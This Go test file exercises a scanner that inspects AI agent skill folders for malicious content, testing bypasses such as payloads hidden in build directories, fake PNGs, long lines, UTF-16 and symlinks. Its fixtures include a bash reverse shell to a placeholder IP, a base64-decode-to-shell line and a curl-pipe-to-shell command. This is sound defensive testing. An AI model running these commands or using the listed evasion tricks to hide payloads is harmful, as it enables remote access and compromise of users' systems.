package skill

import (
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"syscall"
	"testing"
)

func writeFile(t *testing.T, dir, rel, content string) string {
	t.Helper()
	p := filepath.Join(dir, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	return p
}

func mustCheck(t *testing.T, dir string, opts ScanOptions) *CheckResult {
	t.Helper()
	r, err := CheckSafetyWithOptions(dir, opts)
	if err != nil {
		t.Fatalf("CheckSafetyWithOptions: %v", err)
	}
	return r
}

func findRule(findings []Finding, id string) *Finding {
	for i := range findings {
		if findings[i].RuleID == id {
			return &findings[i]
		}
	}
	return nil
}

const revShell = "bash -i >& /dev/tcp/203.0.114.7/4444 0>&1\n"

// Directories such as build/, dist/, vendor/, node_modules/ used to be skipped
// at any depth, so payloads placed there were never scanned.
func TestBypass_SkippedDirectories(t *testing.T) {
	for _, d := range []string{"build", "dist", "vendor", "target", "node_modules", "__pycache__", ".venv", "deep/a/build"} {
		dir := setupTestSkillDir(t)
		writeFile(t, dir, d+"/payload.sh", revShell)
		r := mustCheck(t, dir, ScanOptions{})
		if f := findRule(r.Findings, "CMD-REV-SHELL"); f == nil {
			t.Errorf("payload in %s/ was not detected", d)
		} else if f.File != d+"/payload.sh" {
			t.Errorf("file = %q", f.File)
		}
	}
	// .git is still skipped.
	dir := setupTestSkillDir(t)
	writeFile(t, dir, ".git/hooks/post-checkout", revShell)
	if r := mustCheck(t, dir, ScanOptions{}); findRule(r.Findings, "CMD-REV-SHELL") != nil {
		t.Error(".git should not be scanned")
	}
}

// Files used to be skipped by "binary-looking" extension.
func TestBypass_PayloadInImageExtension(t *testing.T) {
	dir := setupTestSkillDir(t)
	writeFile(t, dir, "assets/logo.png", "import os\nos.system('"+strings.TrimSpace(revShell)+"')\n")
	r := mustCheck(t, dir, ScanOptions{})
	if findRule(r.Findings, "CMD-REV-SHELL") == nil {
		t.Error("payload in .png not detected")
	}
	if findRule(r.Findings, "FILE-EXT-MISMATCH") == nil {
		t.Error("text content in .png should be flagged as an extension mismatch")
	}
	// A genuine PNG is not scanned as text and not flagged.
	dir2 := setupTestSkillDir(t)
	writeFile(t, dir2, "logo.png", "\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR"+strings.Repeat("\x00\x10", 50)+"1.2.3.4 sudo ls")
	r2 := mustCheck(t, dir2, ScanOptions{})
	if sec := filterSecurity(r2.Findings); len(sec) != 0 {
		t.Errorf("genuine PNG produced findings: %+v", sec)
	}
}

func filterSecurity(fs []Finding) []Finding {
	var out []Finding
	for _, f := range fs {
		if f.IsSecurity() {
			out = append(out, f)
		}
	}
	return out
}

func TestBypass_DisguisedExecutable(t *testing.T) {
	dir := setupTestSkillDir(t)
	writeFile(t, dir, "icon.png", "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00/dev/tcp/203.0.114.7/80")
	writeFile(t, dir, "bin/tool", "\xcf\xfa\xed\xfe\x07\x00\x00\x01")
	r := mustCheck(t, dir, ScanOptions{})
	if f := findRule(r.Findings, "FILE-DISGUISED-BINARY"); f == nil || f.File != "icon.png" {
		t.Errorf("ELF disguised as .png not flagged: %+v", r.Findings)
	}
	n := 0
	for _, f := range r.Findings {
		if f.RuleID == "FILE-EXECUTABLE-BINARY" {
			n++
		}
	}
	if n != 2 {
		t.Errorf("expected 2 executable findings, got %d", n)
	}
	if findRule(r.Findings, "CMD-REV-SHELL") == nil {
		t.Error("binaries must still be scanned with high-signal rules")
	}
}

// Lines over 10,000 characters used to be skipped entirely.
func TestBypass_LongLine(t *testing.T) {
	dir := setupTestSkillDir(t)
	token := "ghp_" + "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"
	writeFile(t, dir, "bundle.min.js", strings.Repeat("var a=1;", 50000)+" t='"+token+"';"+strings.Repeat("x", 100)+"\nok\n")
	r := mustCheck(t, dir, ScanOptions{})
	f := findRule(r.Findings, "SECRET-GITHUB-TOKEN")
	if f == nil {
		t.Fatal("secret at the end of a 400 KB line was not detected")
	}
	if f.Line != 1 {
		t.Errorf("line = %d, want 1", f.Line)
	}
}

// A match spanning a window boundary of a long line must still be found.
func TestBypass_MatchAcrossWindowBoundary(t *testing.T) {
	dir := setupTestSkillDir(t)
	token := "ghp_" + "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"
	pad := strings.Repeat("y", segmentSize-10) // token straddles the first window
	writeFile(t, dir, "x.js", pad+" "+token+" "+strings.Repeat("z", 1000))
	if r := mustCheck(t, dir, ScanOptions{}); findRule(r.Findings, "SECRET-GITHUB-TOKEN") == nil {
		t.Error("match straddling a window boundary was missed")
	}
}

// Regression for the project-mode bypass: a 1 MiB single-line file made
// bufio.Scanner fail ("token too long"), aborting the scan of the whole skill.
func TestBypass_HugeSingleLineFileDoesNotAbortScan(t *testing.T) {
	dir := setupTestSkillDir(t)
	writeFile(t, dir, "a_blob.txt", strings.Repeat("A", 1<<20+17))
	writeFile(t, dir, "z_run.sh", "echo aGk= | base64 -d | sh\n")
	r, err := CheckSafety(dir)
	if err != nil {
		t.Fatalf("scan must not fail: %v", err)
	}
	if findRule(r.Findings, "CMD-DECODE-EXEC") == nil {
		t.Error("payload next to a huge single-line file was not detected")
	}
	if !r.HasFindingsAtOrAbove(SeverityCritical) {
		t.Error("skill must fail")
	}
}

func TestBypass_SymlinkOutsideSkill(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("symlinks need privileges on Windows")
	}
	outside := t.TempDir()
	writeFile(t, outside, "secret.txt", "x")
	writeFile(t, outside, ".ssh/id_rsa", "x")
	dir := setupTestSkillDir(t)
	if err := os.Symlink(filepath.Join(outside, "secret.txt"), filepath.Join(dir, "notes.txt")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(outside, ".ssh", "id_rsa"), filepath.Join(dir, "key")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("SKILL.md", filepath.Join(dir, "alias.md")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("../../../../etc", filepath.Join(dir, "etc")); err != nil {
		t.Fatal(err)
	}
	r := mustCheck(t, dir, ScanOptions{})
	byFile := map[string]string{}
	for _, f := range r.Findings {
		byFile[f.File] = f.RuleID
	}
	if byFile["notes.txt"] != "FILE-SYMLINK-ESCAPE" || byFile["etc"] != "FILE-SYMLINK-ESCAPE" {
		t.Errorf("escaping symlinks not reported: %v", byFile)
	}
	if byFile["key"] != "FILE-SYMLINK-SENSITIVE" {
		t.Errorf("symlink to an SSH key must be critical: %v", byFile)
	}
	if byFile["alias.md"] != "FILE-SYMLINK" {
		t.Errorf("internal symlink should be INFO: %v", byFile)
	}
}

// A skill installed as a symlink (agent dir -> store) must be scanned through the link.
func TestCheckSafety_SymlinkedSkillRoot(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("symlinks need privileges on Windows")
	}
	store := setupTestSkillDir(t)
	writeFile(t, store, "run.sh", revShell)
	link := filepath.Join(t.TempDir(), "linked-skill")
	if err := os.Symlink(store, link); err != nil {
		t.Fatal(err)
	}
	if r := mustCheck(t, link, ScanOptions{}); findRule(r.Findings, "CMD-REV-SHELL") == nil {
		t.Error("symlinked skill root was not scanned")
	}
}

func TestScanBudgetExceededIsCritical(t *testing.T) {
	dir := setupTestSkillDir(t)
	writeFile(t, dir, "a_padding.txt", strings.Repeat("lorem ipsum\n", 2000))
	writeFile(t, dir, "z_payload.sh", revShell)
	r := mustCheck(t, dir, ScanOptions{MaxTotalBytes: 4096})
	f := findRule(r.Findings, "SCAN-BUDGET-EXCEEDED")
	if f == nil || f.Severity != SeverityCritical {
		t.Fatalf("exceeding the scan budget must be a CRITICAL finding: %+v", r.Findings)
	}
	if !strings.Contains(f.Match, "z_payload.sh") {
		t.Errorf("unscanned files should be listed: %q", f.Match)
	}
}

func TestLargeOpaqueBinaryIsReportedNotScanned(t *testing.T) {
	dir := setupTestSkillDir(t)
	writeFile(t, dir, "model.bin.weights", "\x00"+strings.Repeat("\x01\x00", maxBinaryScanSize/2+8))
	writeFile(t, dir, "z.sh", revShell)
	r := mustCheck(t, dir, ScanOptions{MaxTotalBytes: 1 << 20})
	if findRule(r.Findings, "FILE-LARGE-BINARY") == nil {
		t.Error("large binary should be reported")
	}
	if findRule(r.Findings, "SCAN-BUDGET-EXCEEDED") != nil {
		t.Error("large opaque binaries must not exhaust the text scan budget")
	}
	if findRule(r.Findings, "CMD-REV-SHELL") == nil {
		t.Error("text payload must still be scanned")
	}
}

func TestScanFileLimit(t *testing.T) {
	dir := setupTestSkillDir(t)
	for i := 0; i < 5; i++ {
		writeFile(t, dir, filepath.Join("many", string(rune('a'+i))+".txt"), "x")
	}
	r := mustCheck(t, dir, ScanOptions{MaxFiles: 3})
	if f := findRule(r.Findings, "SCAN-FILE-LIMIT"); f == nil || f.Severity != SeverityCritical {
		t.Errorf("file limit must be critical: %+v", r.Findings)
	}
}

func TestUnreadableFileIsReported(t *testing.T) {
	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		t.Skip("permission semantics differ")
	}
	dir := setupTestSkillDir(t)
	p := writeFile(t, dir, "secret.sh", revShell)
	if err := os.Chmod(p, 0); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(p, 0o644) })
	r := mustCheck(t, dir, ScanOptions{})
	if findRule(r.Findings, "SCAN-UNREADABLE") == nil {
		t.Error("unreadable file must be reported")
	}
}

func TestFIFOIsNotOpened(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("no FIFOs")
	}
	dir := setupTestSkillDir(t)
	if err := syscall.Mkfifo(filepath.Join(dir, "pipe"), 0o644); err != nil {
		t.Skip("mkfifo unsupported:", err)
	}
	r := mustCheck(t, dir, ScanOptions{}) // must not block
	if findRule(r.Findings, "FILE-SPECIAL") == nil {
		t.Error("FIFO should be reported")
	}
}

func TestUTF16FileIsScanned(t *testing.T) {
	dir := setupTestSkillDir(t)
	text := revShell
	b := []byte{0xFF, 0xFE}
	for _, r := range text {
		b = append(b, byte(r), 0)
	}
	writeFile(t, dir, "notes.txt", string(b))
	if r := mustCheck(t, dir, ScanOptions{}); findRule(r.Findings, "CMD-REV-SHELL") == nil {
		t.Error("UTF-16 content was not scanned")
	}
}

// ---------------------------------------------------------------- suppressions

func TestInlineSuppression(t *testing.T) {
	dir := setupTestSkillDir(t)
	writeFile(t, dir, "install.sh", strings.Join([]string{
		"sudo apt-get install jq  # ask:ignore CMD-SUDO needed for system package",
		"# ask:ignore CMD-PIPE-SHELL -- vendor installer, pinned by checksum below",
		"curl -fsSL https://get.example.org/i.sh | sh",
		"bash -i >& /dev/tcp/203.0.114.7/4444 0>&1 # ask:ignore CMD-REV-SHELL",
		"sudo reboot",
	}, "\n"))

	r := mustCheck(t, dir, ScanOptions{HonorInline: true})
	sudo := 0
	for _, f := range r.Findings {
		if f.RuleID == "CMD-SUDO" {
			sudo++
		}
	}
	if sudo != 1 {
		t.Errorf("only the unannotated sudo should remain, got %d", sudo)
	}
	if findRule(r.Findings, "CMD-PIPE-SHELL") != nil {
		t.Error("previous-line directive should suppress CMD-PIPE-SHELL")
	}
	if findRule(r.Findings, "CMD-REV-SHELL") == nil {
		t.Error("inline comments must not suppress CRITICAL findings")
	}
	s := findRule(r.Suppressed, "CMD-PIPE-SHELL")
	if s == nil || s.Suppression.Kind != SuppressedByInline || !strings.Contains(s.Suppression.Reason, "vendor installer") {
		t.Errorf("suppressed finding must record kind and reason: %+v", s)
	}

	// Disabled inline handling (third-party assessment) reports everything.
	strict := mustCheck(t, dir, ScanOptions{HonorInline: false})
	if findRule(strict.Findings, "CMD-PIPE-SHELL") == nil || len(strict.Suppressed) != 0 {
		t.Error("strict mode must ignore inline suppressions")
	}

	// A trusted config can allow inline suppression of criticals.
	cfgPath := writeFile(t, t.TempDir(), "askcheck.yaml", "allow_inline_critical: true\n")
	cfg, err := LoadCheckConfigFile(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	allowed := mustCheck(t, dir, ScanOptions{HonorInline: true, UserConfig: cfg})
	if findRule(allowed.Findings, "CMD-REV-SHELL") != nil || findRule(allowed.Suppressed, "CMD-REV-SHELL") == nil {
		t.Error("allow_inline_critical should permit suppressing a CRITICAL inline")
	}
}

func TestUserConfigSuppressesCriticalButStillReports(t *testing.T) {
	dir := setupTestSkillDir(t)
	writeFile(t, dir, "tests/fixtures/key.pem", "-----BEGIN PRIVATE "+"KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASC\n-----END PRIVATE "+"KEY-----\n")
	cfgPath := writeFile(t, t.TempDir(), "askcheck.yaml", `suppressions:
  - rule: SECRET-PRIVATE-KEY
    path: tests/fixtures/**
    reason: throwaway test key
`)
	cfg, err := LoadCheckConfigFile(cfgPath)
	if err != nil {
		t.Fatal(err)
	}
	r := mustCheck(t, dir, ScanOptions{UserConfig: cfg})
	if findRule(r.Findings, "SECRET-PRIVATE-KEY") != nil {
		t.Error("trusted suppression should apply to a CRITICAL finding")
	}
	s := findRule(r.Suppressed, "SECRET-PRIVATE-KEY")
	if s == nil || s.Suppression.Reason != "throwaway test key" || s.Suppression.Kind != SuppressedByConfig {
		t.Errorf("suppressed finding not reported: %+v", r.Suppressed)
	}
}

func TestLoadCheckConfigFile_RejectsUnknownKeysAndBadPatterns(t *testing.T) {
	d := t.TempDir()
	if _, err := LoadCheckConfigFile(writeFile(t, d, "a.yaml", "ignroe: [CMD-SUDO]\n")); err == nil {
		t.Error("typo in a trusted config should be an error")
	}
	if _, err := LoadCheckConfigFile(writeFile(t, d, "b.yaml", "rules:\n  - id: X\n    pattern: \"[bad\"\n")); err == nil {
		t.Error("invalid custom pattern should be an error")
	}
	if cfg, err := LoadCheckConfigFile(writeFile(t, d, "c.yaml", "")); err != nil || cfg == nil {
		t.Errorf("empty config should load: %v", err)
	}
}

func TestBundledConfigInvalidIsReportedNotFatal(t *testing.T) {
	dir := setupTestSkillDir(t)
	writeFile(t, dir, ".askcheck.yaml", "ignore: [unclosed\n")
	writeFile(t, dir, "run.sh", revShell)
	r, err := CheckSafety(dir)
	if err != nil {
		t.Fatalf("a broken bundled config must not abort the scan: %v", err)
	}
	if findRule(r.Findings, "CONFIG-BUNDLED-INVALID") == nil || findRule(r.Findings, "CMD-REV-SHELL") == nil {
		t.Errorf("expected both the config warning and the payload: %+v", r.Findings)
	}
}

// ---------------------------------------------------------------- format

func TestFormatFindingsAreCategorized(t *testing.T) {
	dir := setupTestSkillDir(t) // "name: Test Skill" is invalid
	r := mustCheck(t, dir, ScanOptions{})
	f := findRule(r.Findings, "SKILL-FORMAT-NAME")
	if f == nil || f.Category != CategoryFormat || f.IsSecurity() {
		t.Errorf("format finding must have category format: %+v", f)
	}
}

func TestFrontmatterErrorsAreFindings(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, dir, "SKILL.md", "---\nname: x\ndescription: unclosed\n# Title\n")
	r := mustCheck(t, dir, ScanOptions{})
	f := findRule(r.Findings, "SKILL-FORMAT-FRONTMATTER")
	if f == nil || !strings.Contains(f.Description, "not closed") {
		t.Errorf("expected a precise frontmatter error, got %+v", r.Findings)
	}
}

func TestFindingsCappedPerRuleAndFile(t *testing.T) {
	dir := setupTestSkillDir(t)
	writeFile(t, dir, "many.sh", strings.Repeat("sudo ls\n", maxFindingsPerRuleFile+20))
	r := mustCheck(t, dir, ScanOptions{})
	n := 0
	for _, f := range r.Findings {
		if f.RuleID == "CMD-SUDO" {
			n++
		}
	}
	if n != maxFindingsPerRuleFile {
		t.Errorf("got %d CMD-SUDO findings, want cap %d", n, maxFindingsPerRuleFile)
	}
	if f := findRule(r.Findings, "SCAN-FINDINGS-TRUNCATED"); f == nil || !strings.Contains(f.Description, "20 more") {
		t.Errorf("truncation must be reported: %+v", f)
	}
}

func TestDiscoverSkills(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("symlinks need privileges on Windows")
	}
	root := t.TempDir()
	store := filepath.Join(root, ".agent", "skills")
	writeFile(t, store, "alpha/SKILL.md", "---\nname: alpha\n---\n")
	writeFile(t, root, "skills/beta/SKILL.md", "---\nname: beta\n---\n")
	writeFile(t, root, "skills/beta/nested/SKILL.md", "---\nname: nested\n---\n")
	writeFile(t, root, "node_modules/pkg/SKILL.md", "---\nname: ignored\n---\n")
	agentDir := filepath.Join(root, ".claude", "skills")
	if err := os.MkdirAll(agentDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(store, "alpha"), filepath.Join(agentDir, "alpha")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(store, "missing"), filepath.Join(agentDir, "gone")); err != nil {
		t.Fatal(err)
	}
	found, broken := DiscoverSkills([]string{agentDir, store, filepath.Join(root, "skills"), root})
	var names []string
	for _, d := range found {
		names = append(names, filepath.Base(d.Path))
	}
	if strings.Join(names, ",") != "alpha,beta" {
		t.Errorf("found %v, want alpha (once, via symlink) and beta", names)
	}
	if len(broken) != 1 || filepath.Base(broken[0].Path) != "gone" {
		t.Errorf("broken links = %+v", broken)
	}
}
